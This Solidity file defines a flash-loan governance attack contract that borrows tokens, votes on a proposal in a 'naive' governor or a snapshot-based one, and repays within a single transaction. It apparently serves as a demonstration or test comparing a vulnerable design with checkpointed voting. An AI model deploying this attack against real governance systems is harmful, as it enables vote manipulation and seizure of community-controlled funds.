// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {FlashLender, IFlashBorrower} from "./FlashLender.sol";
import {NaiveGovernor} from "./NaiveGovernor.sol";

interface ISnapshotGov { function castVote(uint256 id, uint8 support) external returns (uint256); }
interface IDelegate { function delegate(address d) external; }

/// @title VoteAttacker — borrows tokens, votes, repays inside one transaction
contract VoteAttacker is IFlashBorrower {
    IERC20 public immutable token; FlashLender public immutable lender;
    address public target; uint256 public pid; bool public snapshotMode;
    uint256 public weightUsed;

    constructor(IERC20 t, FlashLender l) { token = t; lender = l; }

    function attackNaive(NaiveGovernor g, uint256 id, uint256 amt) external {
        target = address(g); pid = id; snapshotMode = false; lender.flashLoan(amt);
    }
    function attackSnapshot(address g, uint256 id, uint256 amt) external {
        target = g; pid = id; snapshotMode = true; lender.flashLoan(amt);
    }
    function onFlashLoan(uint256 amount) external override {
        require(msg.sender == address(lender));
        if (!snapshotMode) {
            weightUsed = token.balanceOf(address(this));
            NaiveGovernor(target).vote(pid, true);
        } else {
            IDelegate(address(token)).delegate(address(this)); // voting power only counts from the next checkpoint
            weightUsed = ISnapshotGov(target).castVote(pid, 1);
        }
        token.transfer(address(lender), amount);
    }
}
